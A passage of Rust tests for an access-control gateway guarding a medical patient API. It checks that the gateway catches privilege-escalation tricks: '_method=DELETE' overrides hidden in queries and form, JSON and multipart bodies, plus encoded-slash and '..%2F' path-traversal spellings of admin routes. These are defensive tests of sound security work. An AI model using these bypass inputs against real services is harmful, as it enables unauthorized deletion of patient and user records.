        assert_eq!(in_form.record.decision_path, DecisionPath::JevDeny);
        let query = RequestFacts {
            query: Some("_method=DELETE"),
            ..call_as("POST", "/api/patients/7005", "doctor-a", 2_000)
        };
        let in_query = judge.judge(&site, &query).await;
        assert_eq!(in_query.record.decision_path, DecisionPath::JevDeny);
        for verdict in [in_form, in_query] {
            let trace = verdict
                .record
                .trace
                .function
                .expect("the trace names the function");
            assert_eq!(trace.attempt, Some(Attempt::OverPrivilege));
            assert_eq!(trace.entry.as_deref(), Some("DELETE /api/patients/{id}"));
        }
    }

    #[tokio::test]
    async fn an_override_that_is_no_method_is_ignored() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = functions_site(false);
        judge.observe(
            &site,
            &shown("/api/patients", br#"{"items":[{"id":"7005"}]}"#, "doctor-a"),
        );
        let plain = judge
            .judge(
                &site,
                &call_as("POST", "/api/patients/7005", "doctor-a", 1_000),
            )
            .await;
        for (index, value) in ["DELETE FROM", "", "X", "TOOLONGMETHOD"]
            .into_iter()
            .enumerate()
        {
            let overrides = [value.to_owned()];
            let verdict = judge
                .judge(
                    &site,
                    &RequestFacts {
                        method_overrides: &overrides,
                        headers: &[],
                        ..call_as(
                            "POST",
                            "/api/patients/7005",
                            "doctor-a",
                            2_000 + index as u64,
                        )
                    },
                )
                .await;
            assert!(verdict.record.trace.function.is_none(), "{value:?}");
            assert_eq!(
                verdict.record.decision_path, plain.record.decision_path,
                "{value:?}"
            );
        }
    }

    #[tokio::test]
    async fn a_lower_case_transport_method_is_looked_up_in_upper_case() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = functions_site(false);
        confirm_identity(&judge, &site, "doctor-a");
        judge.observe(
            &site,
            &shown("/api/patients", br#"{"items":[{"id":"7005"}]}"#, "doctor-a"),
        );
        let verdict = judge
            .judge(
                &site,
                &call_as("delete", "/api/patients/7005", "doctor-a", 1_000),
            )
            .await;
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        let trace = verdict
            .record
            .trace
            .function
            .expect("the trace names the function");
        assert_eq!(trace.key, "DELETE /api/patients/{id}");
        assert_eq!(trace.attempt, Some(Attempt::OverPrivilege));
    }

    #[tokio::test]
    async fn an_encoded_slash_is_looked_up_as_a_slash_too() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = functions_site(false);
        judge.observe(
            &site,
            &shown("/api/home", br#"{"doctor":{"id":"DR-A"}}"#, "doctor-a"),
        );
        for (now_ms, path) in [
            (1_000, "/api/admin%2Fexport"),
            (2_000, "/api/x/..%2Fadmin/export"),
        ] {
            let verdict = judge
                .judge(&site, &call_as("POST", path, "doctor-a", now_ms))
                .await;
            assert_eq!(
                verdict.record.decision_path,
                DecisionPath::JevDeny,
                "{path}"
            );
            let trace = verdict
                .record
                .trace
                .function
                .expect("the trace names the function");
            assert_eq!(
                trace.entry.as_deref(),
                Some("POST /api/admin/export"),
                "{path}"
            );
            assert_eq!(trace.attempt, Some(Attempt::OverPrivilege), "{path}");
        }
    }

    #[tokio::test]
    async fn a_head_on_an_admin_get_function_is_an_attempt_and_options_is_not() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(
            r#","mode":"enforce","objects":{"functions":[{"key":"GET /api/admin/search","source":"rule","tier":"admin","reliability":"high"}]}"#,
        );
        judge.observe(
            &site,
            &shown("/api/home", br#"{"doctor":{"id":"DR-A"}}"#, "doctor-a"),
        );
        let head = judge
            .judge(
                &site,
                &call_as("HEAD", "/api/admin/search", "doctor-a", 1_000),
            )
            .await;
        assert_eq!(head.record.decision_path, DecisionPath::JevDeny);
        let trace = head
            .record
            .trace
            .function
            .expect("the trace names the function");
        assert_eq!(trace.entry.as_deref(), Some("GET /api/admin/search"));
        assert_eq!(trace.attempt, Some(Attempt::OverPrivilege));
        let options = judge
            .judge(
                &site,
                &call_as("OPTIONS", "/api/admin/search", "doctor-a", 2_000),
            )
            .await;
        assert!(options.record.trace.function.is_none());
        assert_ne!(options.record.decision_path, DecisionPath::JevDeny);
    }

    #[tokio::test]
    async fn observe_mode_forwards_an_attempt_as_would_block() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = functions_site_in(r#","mode":"observe""#, false);
        judge.observe(
            &site,
            &shown("/api/home", br#"{"doctor":{"id":"DR-A"}}"#, "doctor-a"),
        );
        let verdict = judge
            .judge(
                &site,
                &call_as("POST", "/api/admin/export", "doctor-a", 1_000),
            )
            .await;
        assert!(verdict.forward);
        assert_eq!(verdict.record.outcome, Outcome::WouldBlock);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
    }

    #[tokio::test]
    async fn an_attempt_follows_the_site_policy_when_jev_is_down() {
        let fake = FakeJev::new();
        fake.fail(JevFailure::Timeout);
        let judge = judge(&fake);
        let denying = functions_site_in(r#","mode":"enforce","on_jev_unavailable":"deny""#, false);
        judge.observe(
            &denying,
            &shown("/api/home", br#"{"doctor":{"id":"DR-A"}}"#, "doctor-a"),
        );
        let refused = judge
            .judge(
                &denying,
                &call_as("POST", "/api/admin/export", "doctor-a", 1_000),
            )
            .await;
        assert!(!refused.forward);
        assert_eq!(refused.refuse_status, 403);
        let allowing =
            functions_site_in(r#","mode":"enforce","on_jev_unavailable":"allow""#, false);
        judge.observe(
            &allowing,
            &shown("/api/home", br#"{"doctor":{"id":"DR-A"}}"#, "doctor-a"),
        );
        let forwarded = judge
            .judge(
                &allowing,
                &call_as("POST", "/api/admin/export", "doctor-a", 2_000),
            )
            .await;
        assert!(forwarded.forward);
        assert_eq!(forwarded.record.outcome, Outcome::Unjudged);
    }

    #[tokio::test]
    async fn a_request_without_a_session_off_an_entry_is_still_no_session() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = functions_site(false);
        let verdict = judge
            .judge(
                &site,
                &RequestFacts {
                    method: "POST",
                    ..get("/api/admin/export", None, None, 1_000)
                },
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.refuse_status, 401);
        assert_eq!(verdict.record.decision_path, DecisionPath::NoSession);
        assert_eq!(fake.calls(), 0);
        assert!(verdict.record.trace.function.is_none());
    }

    #[tokio::test]
    async fn a_bypassed_path_is_not_guarded_by_the_function_table() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(
            r#","mode":"enforce","objects":{"functions":[{"key":"POST /static/export","source":"rule","tier":"admin","reliability":"high"}]}"#,
        );
        let verdict = judge
            .judge(&site, &call_as("POST", "/static/export", "doctor-a", 1_000))
            .await;
        assert_eq!(verdict.record.decision_path, DecisionPath::Bypass);
        assert!(verdict.record.trace.function.is_none());
    }

    #[tokio::test]
    async fn the_credential_in_a_path_never_reaches_the_function_trace() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let credential = "tok-5ecret-0123456789";
        let site = site(
            r#","mode":"enforce","objects":{"functions":[{"key":"POST /api/{id}/export","source":"rule","tier":"admin","reliability":"high"}]}"#,
        );
        confirm(&judge, &site, credential);
        let path = format!("/api/{credential}/export");
        let verdict = judge
            .judge(&site, &call_as("POST", &path, credential, 1_000))
            .await;
        let trace = verdict
            .record
            .trace
            .function
            .clone()
            .expect("the trace names the function");
        assert_eq!(trace.key, "POST /api/<redacted>/export");
        assert_eq!(trace.entry.as_deref(), Some("POST /api/{id}/export"));
        let text = serde_json::to_string(&verdict.record).unwrap();
        assert!(!text.contains(credential), "{text}");
    }

    #[tokio::test]
    async fn an_unknown_function_is_sent_to_jev_when_the_site_asks() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = asking_site();
        judge.observe(
            &site,
            &shown("/api/patients", br#"{"items":[{"id":"7"}]}"#, "doctor-a"),
        );
        let verdict = judge
            .judge(&site, &call_as("GET", "/metrics", "doctor-a", 1_000))
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        assert_eq!(function_shown(&fake, 0), json!({"known": false}));
        let trace = verdict
            .record
            .trace
            .function
            .expect("the trace names the unknown function");
        assert_eq!(trace.key, "GET /metrics");
        assert_eq!(trace.known, Some(false));
        assert_eq!(trace.entry, None);
    }

    #[tokio::test]
    async fn an_unknown_function_jev_allows_is_served_from_the_cache_next_time() {
        let fake = FakeJev::new();
        fake.answer("ALLOW", "BENIGN");
        let judge = judge(&fake);
        let site = asking_site();
        judge.observe(
            &site,
            &shown("/api/patients", br#"{"items":[{"id":"7"}]}"#, "doctor-a"),
        );
        let first = judge
            .judge(&site, &call_as("GET", "/metrics", "doctor-a", 1_000))
            .await;
        assert_eq!(first.record.decision_path, DecisionPath::JevAllow);
        let second = judge
            .judge(&site, &call_as("GET", "/metrics", "doctor-a", 2_000))
            .await;
        assert_eq!(second.record.decision_path, DecisionPath::CachedAllow);
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn a_cached_allow_does_not_settle_a_request_that_names_an_administrator_function() {
        // The cache key leaves out the method overrides, so the plain request's cached allow has
        // the same key as the override. The read guard in `plan` keeps that allow from settling it.
        let fake = FakeJev::new();
        fake.answer("ALLOW", "BENIGN");
        let judge = judge(&fake);
        let site = functions_site(false);
        judge.observe(
            &site,
            &shown("/api/home", br#"{"doctor":{"id":"DR-A"}}"#, "doctor-a"),
        );
        let plain = judge
            .judge(
                &site,
                &call_as("POST", "/api/patients/8", "doctor-a", 1_000),
            )
            .await;
        assert_eq!(plain.record.decision_path, DecisionPath::JevAllow);
        let cached = judge
            .judge(
                &site,
                &call_as("POST", "/api/patients/8", "doctor-a", 2_000),
            )
            .await;
        assert_eq!(cached.record.decision_path, DecisionPath::CachedAllow);
        assert_eq!(fake.calls(), 1);
        let overrides = ["DELETE".to_owned()];
        let attempt = judge
            .judge(
                &site,
                &RequestFacts {
                    method_overrides: &overrides,
                    headers: &[],
                    ..call_as("POST", "/api/patients/8", "doctor-a", 3_000)
                },
            )
            .await;
        assert_eq!(attempt.record.decision_path, DecisionPath::JevAllow);
        assert_eq!(fake.calls(), 2);
        assert_eq!(
            function_shown(&fake, 1),
            json!({"tier": "admin", "attempt": "over_privilege"})
        );
    }

    #[tokio::test]
    async fn an_allow_of_a_request_that_names_an_administrator_function_is_not_cached() {
        // The attempt is judged and Jev allows it. That allow must not settle the plain request,
        // which shares its cache key: the write guard in `remember_allow` keeps it out of the cache.
        let fake = FakeJev::new();
        fake.answer("ALLOW", "BENIGN");
        let judge = judge(&fake);
        let site = functions_site(false);
        judge.observe(
            &site,
            &shown("/api/home", br#"{"doctor":{"id":"DR-A"}}"#, "doctor-a"),
        );
        let overrides = ["DELETE".to_owned()];
        let attempt = judge
            .judge(
                &site,
                &RequestFacts {
                    method_overrides: &overrides,
                    headers: &[],
                    ..call_as("POST", "/api/patients/8", "doctor-a", 1_000)
                },
            )
            .await;
        assert_eq!(attempt.record.decision_path, DecisionPath::JevAllow);
        let plain = judge
            .judge(
                &site,
                &call_as("POST", "/api/patients/8", "doctor-a", 2_000),
            )
            .await;
        assert_eq!(plain.record.decision_path, DecisionPath::JevAllow);
        assert_eq!(fake.calls(), 2);
    }

    /// A site whose table holds an administrator's `DELETE /api/users/{id}`: the function a method field
    /// names in a request that is otherwise a plain `POST /api/users/5`.
    fn users_site() -> SiteSpec {
        site(&format!(
            r#","mode":"enforce","objects":{}"#,
            objects_with(
                r#","functions":[{"key":"DELETE /api/users/{id}","source":"rule","tier":"admin","reliability":"high"}]"#
            )
        ))
    }

    /// The attempt the trace of a judgement records, `None` when it records none or names no function.
    fn attempt_of(verdict: &Judgement) -> Option<Attempt> {
        verdict
            .record
            .trace
            .function
            .as_ref()
            .and_then(|function| function.attempt)
    }

    /// Asserts that a judgement stopped an over-privilege attempt on `DELETE /api/users/{id}`.
    fn assert_users_delete_attempt(verdict: &Judgement) {
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        let trace = verdict
            .record
            .trace
            .function
            .clone()
            .expect("the trace names the function");
        assert_eq!(trace.entry.as_deref(), Some("DELETE /api/users/{id}"));
        assert_eq!(trace.attempt, Some(Attempt::OverPrivilege));
    }

    #[tokio::test]
    async fn a_method_field_behind_two_hundred_values_is_judged_by_the_stricter_method() {
        // `_method=DELETE` comes after the 200th value: in the query, in a form body and in a JSON body.
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = users_site();
        judge.observe(
            &site,
            &shown("/api/home", br#"{"doctor":{"id":"DR-A"}}"#, "doctor-a"),
        );
        let filler = (0..197)
            .map(|i| format!("k{i}=v{i}"))
            .collect::<Vec<_>>()
            .join("&");
        let pairs = format!("{filler}&_method=DELETE");
        let mut members = (1..=200)
            .map(|i| format!(r#""A{i:03}":"v{i}""#))
            .collect::<Vec<_>>();
        members.push(r#""_method":"DELETE""#.to_owned());
        let json = format!("{{{}}}", members.join(","));
        let in_query = judge
            .judge(
                &site,
                &RequestFacts {
                    query: Some(&pairs),
                    ..call_as("POST", "/api/users/5", "doctor-a", 1_000)
                },
            )
            .await;
        assert_users_delete_attempt(&in_query);
        let in_form = judge
            .judge(
                &site,
                &RequestFacts {
                    content_type: Some("application/x-www-form-urlencoded"),
                    body: pairs.as_bytes(),
                    ..call_as("POST", "/api/users/5", "doctor-a", 2_000)
                },
            )
            .await;
        assert_users_delete_attempt(&in_form);
        let in_json = judge
            .judge(
                &site,
                &RequestFacts {
                    content_type: Some("application/json"),
                    body: json.as_bytes(),
                    ..call_as("POST", "/api/users/5", "doctor-a", 3_000)
                },
            )
            .await;
        assert_users_delete_attempt(&in_json);
        assert_eq!(
            function_shown(&fake, 0),
            json!({"tier": "admin", "attempt": "over_privilege"})
        );
    }

    #[tokio::test]
    async fn a_method_field_in_a_multipart_body_is_judged_by_the_stricter_method() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = users_site();
        judge.observe(
            &site,
            &shown("/api/home", br#"{"doctor":{"id":"DR-A"}}"#, "doctor-a"),
        );
        let upload = "multipart/form-data; boundary=b";
        let delete: &[u8] =
            b"--b\r\nContent-Disposition: form-data; name=\"_method\"\r\n\r\nDELETE\r\n--b--\r\n";
        let put: &[u8] =
            b"--b\r\nContent-Disposition: form-data; name=\"_method\"\r\n\r\nPUT\r\n--b--\r\n";
        let attempt = judge
            .judge(
                &site,
                &RequestFacts {
                    content_type: Some(upload),
                    body: delete,
                    ..call_as("POST", "/api/users/5", "doctor-a", 1_000)
                },
            )
            .await;
        assert_users_delete_attempt(&attempt);
        // The field was read, so it names PUT and the table's DELETE is not reached by it.
        let read = judge
            .judge(
                &site,
                &RequestFacts {
                    content_type: Some(upload),
                    body: put,
                    ..call_as("POST", "/api/users/5", "doctor-a", 2_000)
                },
            )
            .await;
        assert_eq!(attempt_of(&read), None);
    }

    #[tokio::test]
    async fn a_method_field_in_a_json_looking_body_of_another_type_is_judged_by_the_table() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = users_site();
        judge.observe(
            &site,
            &shown("/api/home", br#"{"doctor":{"id":"DR-A"}}"#, "doctor-a"),
        );
        // The body parses as JSON, so it is read as JSON whatever its type. Read as a form, its `_method` would
        // be a field: the request is judged by the method it may name (docs/07 section 7.9.18).
        let form: &[u8] = br#"{"a":"&_method=DELETE&b="}"#;
        let attempt = judge
            .judge(
                &site,
                &RequestFacts {
                    content_type: Some("application/x-www-form-urlencoded"),
                    body: form,
                    ..call_as("POST", "/api/users/5", "doctor-a", 1_000)
                },
            )
            .await;
        assert_users_delete_attempt(&attempt);
        let untyped: &[u8] = br#"{"a=":"&_method=DELETE&b="}"#;
        let attempt = judge
            .judge(
                &site,
                &RequestFacts {
                    body: untyped,
                    ..call_as("POST", "/api/users/5", "doctor-a", 1_100)
                },
            )
            .await;
        assert_users_delete_attempt(&attempt);
        let spaced: &[u8] = br#"{"a": "x y&_method=DELETE&b="}"#;
        let attempt = judge
            .judge(
                &site,
                &RequestFacts {
                    body: spaced,
                    ..call_as("POST", "/api/users/5", "doctor-a", 1_200)
                },
            )
            .await;
        assert_users_delete_attempt(&attempt);
        // Under a JSON type the same JSON is what the origin reads: no method is named.
        let json: &[u8] = br#"{"note":"about _method"}"#;
        let attempt = judge
            .judge(
                &site,
                &RequestFacts {
                    content_type: Some("application/json"),
                    body: json,
                    ..call_as("POST", "/api/users/5", "doctor-a", 1_300)
                },
            )
            .await;
        assert_eq!(attempt_of(&attempt), None);
    }

    #[tokio::test]
    async fn an_unread_method_field_is_judged_by_any_method_of_the_table() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = users_site();
        judge.observe(
            &site,
            &shown("/api/home", br#"{"doctor":{"id":"DR-A"}}"#, "doctor-a"),
        );
        // A body with no type that is not the shape of a form is read as one text, and the origin may still
        // split it into fields: a raw space, an empty segment, a trailing `&`.
        let spaced: &[u8] = b"note=hello world&_method=DELETE";
        let attempt = judge
            .judge(
                &site,
                &RequestFacts {
                    body: spaced,
                    ..call_as("POST", "/api/users/5", "doctor-a", 1_000)
                },
            )
            .await;
        assert_users_delete_attempt(&attempt);
        let empty_segment: &[u8] = b"a=1&&_method=DELETE";
        let attempt = judge
            .judge(
                &site,
                &RequestFacts {
                    body: empty_segment,
                    ..call_as("POST", "/api/users/5", "doctor-a", 1_100)
                },
            )
            .await;
        assert_users_delete_attempt(&attempt);
        let trailing: &[u8] = b"_method=DELETE&";
        let attempt = judge
            .judge(
                &site,
                &RequestFacts {
                    body: trailing,
                    ..call_as("POST", "/api/users/5", "doctor-a", 1_200)
                },
            )
            .await;
        assert_users_delete_attempt(&attempt);
        // A multipart/mixed body the reader does not read, holding `_method`, is judged the same way.
        let mixed: &[u8] = b"--b\r\nContent-Type: text/plain\r\n\r\n_method=DELETE\r\n--b--\r\n";
        let mixed_type = "multipart/mixed; boundary=b";
        let attempt = judge
            .judge(
                &site,
                &RequestFacts {
                    content_type: Some(mixed_type),
                    body: mixed,
                    ..call_as("POST", "/api/users/5", "doctor-a", 2_000)
                },
            )
            .await;
        assert_users_delete_attempt(&attempt);
        // The same body without `_method` names nothing.
        let plain: &[u8] = b"--b\r\nContent-Type: text/plain\r\n\r\nnote\r\n--b--\r\n";
        let ordinary = judge
            .judge(
                &site,
                &RequestFacts {
                    content_type: Some(mixed_type),
                    body: plain,
                    ..call_as("POST", "/api/users/5", "doctor-a", 3_000)
                },
            )
            .await;
        assert_eq!(attempt_of(&ordinary), None);
        // No method of the table reaches `/api/notes/{id}`, so the unread field names no function there.
        let elsewhere = judge
            .judge(
                &site,
                &RequestFacts {
                    content_type: Some(mixed_type),
                    body: mixed,
                    ..call_as("POST", "/api/notes/5", "doctor-a", 4_000)
                },
            )
            .await;
        assert_eq!(attempt_of(&elsewhere), None);
    }

    #[tokio::test]
    async fn an_administrator_is_not_held_by_an_unread_method_field() {
        let fake = FakeJev::new();
        fake.answer("ALLOW", "BENIGN");
        let judge = judge(&fake);
        let site = users_site();
        judge.observe(
            &site,
            &home_for("root", br#"{"doctor":{"id":"DR-A"},"role":"admin"}"#),
        );
        let mixed: &[u8] = b"--b\r\nContent-Type: text/plain\r\n\r\n_method=DELETE\r\n--b--\r\n";
        let verdict = judge
            .judge(
                &site,
                &RequestFacts {
                    content_type: Some("multipart/mixed; boundary=b"),
                    body: mixed,
                    ..call_as("POST", "/api/users/5", "root", 1_000)
                },
            )
            .await;
        assert_eq!(attempt_of(&verdict), None);
    }

    #[tokio::test]
    async fn a_method_field_read_as_a_field_is_judged_by_the_method_it_names() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = users_site();
        judge.observe(
            &site,
            &shown("/api/home", br#"{"doctor":{"id":"DR-A"}}"#, "doctor-a"),
        );
        // A body with no type that is the shape of a form is read as fields, so its `_method` is a value.
        // PUT names no administrator function, so the table's DELETE is not flagged.
        let put: &[u8] = b"_method=PUT&a=1";
        let verdict = judge
            .judge(
                &site,
                &RequestFacts {
                    body: put,
                    ..call_as("POST", "/api/users/5", "doctor-a", 1_000)
                },
            )
            .await;
        assert_eq!(attempt_of(&verdict), None);
        // The same shape naming DELETE is read as that field, and is an attempt on the field's own value.
        let delete: &[u8] = b"_method=DELETE&a=1";
        let verdict = judge
            .judge(
                &site,
                &RequestFacts {
                    body: delete,
                    ..call_as("POST", "/api/users/5", "doctor-a", 2_000)
                },
            )
            .await;
        assert_users_delete_attempt(&verdict);
        // A named part of multipart/mixed is read as a field too: PUT is not an attempt, DELETE is.
        let mixed_put: &[u8] =
            b"--b\r\nContent-Disposition: form-data; name=\"_method\"\r\n\r\nPUT\r\n--b--\r\n";
        let verdict = judge
            .judge(
                &site,
                &RequestFacts {
                    content_type: Some("multipart/mixed; boundary=b"),
                    body: mixed_put,
                    ..call_as("POST", "/api/users/5", "doctor-a", 3_000)
                },
            )
            .await;
        assert_eq!(attempt_of(&verdict), None);
        let mixed_delete: &[u8] =
            b"--b\r\nContent-Disposition: form-data; name=\"_method\"\r\n\r\nDELETE\r\n--b--\r\n";
        let verdict = judge
            .judge(
                &site,
                &RequestFacts {
                    content_type: Some("multipart/mixed; boundary=b"),
                    body: mixed_delete,
                    ..call_as("POST", "/api/users/5", "doctor-a", 4_000)
                },
            )
            .await;
        assert_users_delete_attempt(&verdict);
    }

    #[tokio::test]
    async fn a_named_method_field_with_an_unnamed_multipart_part_uses_the_named_method() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = users_site();
        judge.observe(
            &site,
            &shown("/api/home", br#"{"doctor":{"id":"DR-A"}}"#, "doctor-a"),
        );
        // Named `_method=PUT` paired with an unrelated unnamed plain-text part is judged as PUT,
        // without falling back to the table's DELETE.
        let body: &[u8] =
            b"--b\r\nContent-Disposition: form-data; name=\"_method\"\r\n\r\nPUT\r\n--b\r\nContent-Type: text/plain\r\n\r\nplain note\r\n--b--\r\n";
        let verdict = judge
            .judge(
                &site,
                &RequestFacts {
                    content_type: Some("multipart/form-data; boundary=b"),
                    body,
                    ..call_as("POST", "/api/users/5", "doctor-a", 1_000)
                },
            )
            .await;
        assert_eq!(attempt_of(&verdict), None);
    }

    #[tokio::test]
    async fn a_route_word_under_an_id_function_is_asked_as_unknown() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(
            r#","mode":"enforce","objects":{"ask_unknown_functions":true,"functions":[{"key":"GET /api/patients/{id}","source":"rule"}]}"#,
        );
        judge.observe(
            &site,
            &shown("/api/patients", br#"{"items":[{"id":"7005"}]}"#, "doctor-a"),
        );
        let numbered = judge
            .judge(
                &site,
                &call_as("GET", "/api/patients/7005", "doctor-a", 1_000),
            )
            .await;
        assert_eq!(numbered.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
        // A route word is no value: the `{id}` entry does not cover it, so Jev is asked with the
        // function unknown and refuses it.
        let route_word = judge
            .judge(
                &site,
                &call_as("GET", "/api/patients/export-all", "doctor-a", 2_000),
            )
            .await;
        assert_eq!(route_word.record.decision_path, DecisionPath::JevDeny);
        assert_eq!(fake.calls(), 1);
        assert_eq!(function_shown(&fake, 0), json!({"known": false}));
    }

    #[tokio::test]
    async fn an_administrator_session_is_not_asked_about_an_unknown_function() {
        let fake = FakeJev::new();
        fake.answer("ALLOW", "BENIGN");
        let judge = judge(&fake);
        let site = functions_site(true);
        judge.observe(
            &site,
            &home_for("root", br#"{"doctor":{"id":"DR-A"},"role":"admin"}"#),
        );
        let reports = judge
            .judge(&site, &call_as("GET", "/api/admin/reports", "root", 1_000))
            .await;
        assert_eq!(reports.record.decision_path, DecisionPath::FastAllow);
        assert!(reports.record.trace.function.is_none());
        assert_eq!(fake.calls(), 0);
        // The ordinary session is recognized first: the origin answers an entry with the credential (docs/01
        // section 1.2), so its request is judged as a session's.
        judge.observe(&site, &home_for("doctor-a", br#"{"doctor":{"id":"DR-A"}}"#));
        // The same request from an ordinary session is asked, with the function unknown.
        let doctor = judge
            .judge(
                &site,
                &call_as("GET", "/api/admin/reports", "doctor-a", 2_000),
            )
            .await;
        assert_eq!(fake.calls(), 1);
        assert_eq!(function_shown(&fake, 0), json!({"known": false}));
        assert_eq!(
            doctor.record.trace.function.and_then(|trace| trace.known),
            Some(false)
        );
    }

    #[tokio::test]
    async fn an_administrator_override_to_an_unlisted_method_is_not_unknown() {
        let fake = FakeJev::new();
        fake.answer("ALLOW", "BENIGN");
        let judge = judge(&fake);
        let site = functions_site(true);
        judge.observe(
            &site,
            &home_for("root", br#"{"doctor":{"id":"DR-A"},"role":"admin"}"#),
        );
        let overrides = ["PUT".to_owned()];
        let verdict = judge
            .judge(
                &site,
                &RequestFacts {
                    method_overrides: &overrides,
                    headers: &[],
                    ..call_as("GET", "/api/admin/reports", "root", 1_000)
                },
            )
            .await;
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert!(verdict.record.trace.function.is_none());
        assert_eq!(fake.calls(), 0);
    }

    #[tokio::test]
    async fn a_known_function_is_judged_as_before() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        // GET /api/notes/{id} is not in the table, but the object map declares a position on that route.
        let site = site(
            r#","mode":"enforce","objects":{"classes":[{"id":"patient","name":"患者"}],"slots":[{"key":"GET /api/notes/{id} path[2]","class":"patient","source":"admin"}],"ask_unknown_functions":true,"functions":[{"key":"GET /api/patients","source":"rule"}]}"#,
        );
        judge.observe(
            &site,
            &shown("/api/patients", br#"{"items":[{"id":"7"}]}"#, "doctor-a"),
        );
        let listed = judge
            .judge(&site, &call_as("GET", "/api/patients", "doctor-a", 1_000))
            .await;
        assert_eq!(listed.record.decision_path, DecisionPath::FastAllow);
        let positioned = judge
            .judge(&site, &call_as("GET", "/api/notes/7", "doctor-a", 2_000))
            .await;
        assert_eq!(positioned.record.decision_path, DecisionPath::FastAllow);
        assert!(listed.record.trace.function.is_none());
        assert!(positioned.record.trace.function.is_none());
        assert_eq!(fake.calls(), 0);
    }

    #[tokio::test]
    async fn a_site_that_does_not_ask_leaves_unknown_functions_alone() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = functions_site(false);
        confirm_identity(&judge, &site, "doctor-a");
        let verdict = judge
            .judge(&site, &call_as("GET", "/metrics", "doctor-a", 1_000))
            .await;
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert!(verdict.record.trace.function.is_none());
        assert_eq!(fake.calls(), 0);
    }

    #[tokio::test]
    async fn a_path_without_a_canonical_spelling_is_an_unknown_function() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = asking_site();
        judge.observe(
            &site,
            &shown("/api/patients", br#"{"items":[{"id":"7"}]}"#, "doctor-a"),
        );
        let verdict = judge
            .judge(
                &site,
                &call_as("GET", "/api/patients/%zz", "doctor-a", 1_000),
            )
            .await;
        assert_eq!(fake.calls(), 1);
        assert_eq!(function_shown(&fake, 0), json!({"known": false}));
        assert_eq!(
            verdict.record.trace.function.and_then(|trace| trace.known),
            Some(false)
        );
    }

    #[tokio::test]
    async fn an_entry_request_without_a_credential_on_an_unlearned_method_is_asked() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = asking_site();
        let verdict = judge
            .judge(&site, &call_as("DELETE", "/api/patients", "", 1_000))
            .await;
        assert_eq!(fake.calls(), 1);
        let document: serde_json::Value =
            serde_json::from_str(&fake.sent.lock().unwrap()[0]).unwrap();
        assert_eq!(document["state"]["entry"], json!({"matched": true}));
        assert_eq!(function_shown(&fake, 0), json!({"known": false}));
        assert_eq!(
            verdict.record.trace.function.and_then(|trace| trace.known),
            Some(false)
        );
    }

    #[tokio::test]
    async fn an_override_onto_an_admin_function_from_an_unknown_one_carries_both() {
        let fake = FakeJev::new();
        fake.answer("ALLOW", "BENIGN");
        let judge = judge(&fake);
        let site = site(
            r#","mode":"enforce","objects":{"ask_unknown_functions":true,"functions":[{"key":"DELETE /api/patients/{id}","source":"rule","tier":"admin","reliability":"high"}]}"#,
        );
        judge.observe(
            &site,
            &shown("/api/patients", br#"{"items":[{"id":"7005"}]}"#, "doctor-a"),
        );
        let overrides = ["DELETE".to_owned()];
        let request = RequestFacts {
            method_overrides: &overrides,
            headers: &[],
            ..call_as("POST", "/api/patients/7005", "doctor-a", 1_000)
        };
        let first = judge.judge(&site, &request).await;
        assert_eq!(first.record.decision_path, DecisionPath::JevAllow);
        assert_eq!(
            function_shown(&fake, 0),
            json!({"tier": "admin", "attempt": "over_privilege", "known": false})
        );
        let trace = first
            .record
            .trace
            .function
            .expect("the trace names the function");
        assert_eq!(trace.entry.as_deref(), Some("DELETE /api/patients/{id}"));
        assert_eq!(trace.attempt, Some(Attempt::OverPrivilege));
        assert_eq!(trace.known, Some(false));
        // An attempt is never cached, so the same request is judged again.
        let again = judge
            .judge(
                &site,
                &RequestFacts {
                    method_overrides: &overrides,
                    headers: &[],
                    ..call_as("POST", "/api/patients/7005", "doctor-a", 2_000)
                },
            )
            .await;
        assert_eq!(again.record.decision_path, DecisionPath::JevAllow);
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn a_function_table_that_guards_nothing_leaves_the_state_and_the_record_as_they_were() {
        // The same objects with no function table, and with a table that guards nothing: a plain
        // function and a medium administrator function, the switch off.
        let ordinary = r#","functions":[{"key":"GET /api/patients","source":"rule"},{"key":"GET /api/admin/search","source":"rule","tier":"admin","reliability":"medium"}]"#;
        let mut records = Vec::new();
        for objects in [objects_with(""), objects_with(ordinary)] {
